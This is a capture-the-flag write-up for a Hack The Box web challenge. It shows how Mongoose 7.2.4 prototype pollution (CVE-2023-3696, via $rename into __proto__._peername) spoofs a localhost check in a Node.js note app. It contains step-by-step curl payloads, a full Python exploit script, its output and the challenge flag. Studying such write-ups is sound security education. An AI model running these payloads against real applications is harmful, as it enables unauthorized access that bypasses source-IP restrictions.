---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "easy"
status: active
date_started:
date_completed:
tags:
  - htb
  - challenge
---

## Overview

> [!note] Challenge Scenario  
> We built this note-taking app to be so simple, there can't possibly be any bugs. We even added a door to claim the flag. However, only those who knock from inside may enter!
> **Files:** [[web_secure_notes.zip]]


**Application:** Node.js + Express + Mongoose + MongoDB

The challenge exposes a simple note-taking application with endpoints for creating and updating notes, plus a `/flag` endpoint.

The important restriction is that `/flag` only returns the flag when the request originates from localhost:

```javascript
app.get('/flag', (req, res) => {
    const remoteAddress = req.connection.remoteAddress;

    if (
        remoteAddress === '127.0.0.1' ||
        remoteAddress === '::1' ||
        remoteAddress === '::ffff:127.0.0.1'
    ) {
        res.send(process.env.FLAG ?? 'HTB{f4k3_fl4g_f0r_t3st1ng}');
    } else {
        res.status(403).json({ Message: 'Access denied' });
    }
});
```

The challenge hint:

> "only those who knock from inside may enter"

suggests that the goal is to make the application believe our connection originates from `127.0.0.1`.
## Enumeration

### Initial application discovery

The target exposes a web application on port `31376`.

```bash
curl http://154.57.164.70:31376/
```

The application is a note-taking service.

The relevant endpoints identified from the application source are:

```text
POST /create 201
POST /update 200
GET  /flag   403
```

### Testing `/flag`

```bash
curl http://154.57.164.70:31376/flag
```

The endpoint responds with:

```json
{"Message":"Access denied"}
```

This establishes that the application performs a source-IP check before returning the flag.

The relevant check is:

```javascript
const remoteAddress = req.connection.remoteAddress;

if (
    remoteAddress === '127.0.0.1' ||
    remoteAddress === '::1' ||
    remoteAddress === '::ffff:127.0.0.1'
)
```

Therefore, simply requesting `/flag` remotely is insufficient.

## Vulnerability

The vulnerable code is:

```javascript
app.post('/update', async (req, res) => {
    const { noteId } = req.body;

    await Note.findByIdAndUpdate(noteId, req.body);

    let result = await Note.find({ _id: noteId });

    res.json(result);
});
```

The important observation is that `req.body` is passed directly to:

```javascript
Note.findByIdAndUpdate(noteId, req.body)
```

There is no filtering of MongoDB update operators.

This means an attacker can supply operators such as:

```text
$rename
```

through the JSON request body.

The vulnerable dependency is **Mongoose 7.2.4**, which is affected by **CVE-2023-3696**, a prototype-pollution vulnerability involving the `$rename` operator.

The vulnerable update endpoint allows us to control the MongoDB update object.

The key primitive is:

```json
{
    "$rename": {
        "title": "__proto__._peername.address"
    }
}
```

The important part is the destination:

```text
__proto__._peername.address
```

MongoDB interprets the dotted path as nested object properties.

Conceptually, this transforms:

```javascript
{
    title: "127.0.0.1"
}
```

into something equivalent to:

```javascript
{
    __proto__: {
        _peername: {
            address: "127.0.0.1"
        }
    }
}
```

When Mongoose hydrates the resulting document through `init()`, the nested `__proto__` object can cause properties to be placed onto `Object.prototype`.

This gives us:

```javascript
Object.prototype._peername = {
    address: "127.0.0.1"
}
```

The same technique can be used to populate the other `_peername` properties:

```text
_peername.address
_peername.family
_peername.port
```

### Why this bypasses the localhost check

Node.js exposes the connection address through:

```javascript
req.connection.remoteAddress
```

Internally, the socket's `remoteAddress` value is obtained from `_peername.address`.

Conceptually:

```javascript
get remoteAddress() {
    return this._peername?.address;
}
```

Normally, `_peername` belongs to the socket object.

However, JavaScript property lookup also checks the object's prototype chain.

After polluting:

```javascript
Object.prototype._peername.address
```

a socket without its own `_peername` can resolve:

```text
socket
  ↓
Socket.prototype
  ↓
Object.prototype
  ↓
_peername.address
```

Therefore:

```javascript
req.connection.remoteAddress
```

can resolve to:

```text
127.0.0.1
```

The `/flag` condition then incorrectly considers the request to originate from localhost.

## Exploitation

### Step 1 — Create the address note

First create a note containing the value we want to place into `_peername.address`.

```bash
TARGET="http://154.57.164.70:31376"

curl -X POST "$TARGET/create" \
  -H "Content-Type: application/json" \
  -d '{"title":"127.0.0.1","content":"address"}'
```

Save the returned note ID as `ID1`.

The important data is:

```text
title = 127.0.0.1
```

### Step 2 — Create the family note

Create another note containing `IPv4`:

```bash
curl -X POST "$TARGET/create" \
  -H "Content-Type: application/json" \
  -d '{"title":"IPv4","content":"family"}'
```

Save the returned ID as `ID2`.

### Step 3 — Create the port note

Create a third note containing a port value:

```bash
curl -X POST "$TARGET/create" \
  -H "Content-Type: application/json" \
  -d '{"title":"12345","content":"port"}'
```

Save the returned ID as `ID3`.

At this point we have three documents containing the values required for the `_peername` structure.

### Step 4 — Rename `title` into `_peername.address`

Use the vulnerable `/update` endpoint:

```bash
curl -X POST "$TARGET/update" \
  -H "Content-Type: application/json" \
  -d '{
    "noteId":"ID1",
    "$rename":{
      "title":"__proto__._peername.address"
    }
  }'
```

This moves:

```text
title = 127.0.0.1
```

towards:

```text
__proto__._peername.address
```

### Step 5 — Rename `title` into `_peername.family`

```bash
curl -X POST "$TARGET/update" \
  -H "Content-Type: application/json" \
  -d '{
    "noteId":"ID2",
    "$rename":{
      "title":"__proto__._peername.family"
    }
  }'
```

This supplies:

```text
_peername.family = IPv4
```

### Step 6 — Rename `title` into `_peername.port`

```bash
curl -X POST "$TARGET/update" \
  -H "Content-Type: application/json" \
  -d '{
    "noteId":"ID3",
    "$rename":{
      "title":"__proto__._peername.port"
    }
  }'
```

Now the intended polluted structure is approximately:

```javascript
Object.prototype._peername = {
    address: "127.0.0.1",
    family: "IPv4",
    port: "12345"
}
```

### Step 7 — Trigger Mongoose document hydration

The pollution needs to be triggered when Mongoose hydrates the document.

Send another request to `/update`:

```bash
curl -X POST "$TARGET/update" \
  -H "Content-Type: application/json" \
  -d '{
    "noteId":"ID1",
    "content":"trigger"
  }'
```

The endpoint subsequently executes:

```javascript
Note.find({ _id: noteId })
```

which causes Mongoose to initialize/hydrate the returned document.

This activates the prototype-pollution primitive.

### Step 8 — Request the flag

Finally:

```bash
curl "$TARGET/flag"
```

If successful, the server now evaluates the connection as:

```text
remoteAddress = 127.0.0.1
```

and the localhost check succeeds.

```text
HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}
```

### Exploit Script

The complete exploit can be automated with Python:

![[solve.py]]
```python
#!/usr/bin/env python3

import requests
import sys


def exploit(target):
    session = requests.Session()

    print("[*] Step 1: Creating notes...")

    r1 = session.post(
        f"{target}/create",
        json={
            "title": "127.0.0.1",
            "content": "address"
        }
    )
    id1 = r1.json()["_id"]
    print(f"[+] Address note: {id1}")

    r2 = session.post(
        f"{target}/create",
        json={
            "title": "IPv4",
            "content": "family"
        }
    )
    id2 = r2.json()["_id"]
    print(f"[+] Family note: {id2}")

    r3 = session.post(
        f"{target}/create",
        json={
            "title": "12345",
            "content": "port"
        }
    )
    id3 = r3.json()["_id"]
    print(f"[+] Port note: {id3}")

    print("\n[*] Step 2: Polluting Object.prototype...")

    session.post(
        f"{target}/update",
        json={
            "noteId": id1,
            "$rename": {
                "title": "__proto__._peername.address"
            }
        }
    )
    print("[+] _peername.address = 127.0.0.1")

    session.post(
        f"{target}/update",
        json={
            "noteId": id2,
            "$rename": {
                "title": "__proto__._peername.family"
            }
        }
    )
    print("[+] _peername.family = IPv4")

    session.post(
        f"{target}/update",
        json={
            "noteId": id3,
            "$rename": {
                "title": "__proto__._peername.port"
            }
        }
    )
    print("[+] _peername.port = 12345")

    print("\n[*] Step 3: Triggering Mongoose init()...")

    session.post(
        f"{target}/update",
        json={
            "noteId": id1,
            "content": "trigger"
        }
    )

    print("[+] Prototype pollution triggered")

    print("\n[*] Step 4: Requesting /flag...")

    r = session.get(f"{target}/flag")

    print(f"[+] HTTP status: {r.status_code}")

    if r.status_code == 200:
        print(f"[+] Flag: {r.text}")
    else:
        print(f"[-] Failed: {r.text}")


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} <target_url>")
        print(f"Example: {sys.argv[0]} http://154.57.164.70:31376")
        sys.exit(1)

    exploit(sys.argv[1].rstrip("/"))
```

Run it with:

```bash
python3 exploit.py $target
[*] Step 1: Creating notes...
[+] Address note: 6a9adddd8bb0b3cf891a74bd
[+] Family note: 6a9adddd8bb0b3cf891a74bf
[+] Port note: 6a9adddd8bb0b3cf891a74c1

[*] Step 2: Polluting Object.prototype...
[+] _peername.address = 127.0.0.1
[+] _peername.family = IPv4
[+] _peername.port = 12345

[*] Step 3: Triggering Mongoose init()...
[+] Prototype pollution triggered

[*] Step 4: Requesting /flag...
[+] HTTP status: 200
[+] Flag: HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}
```
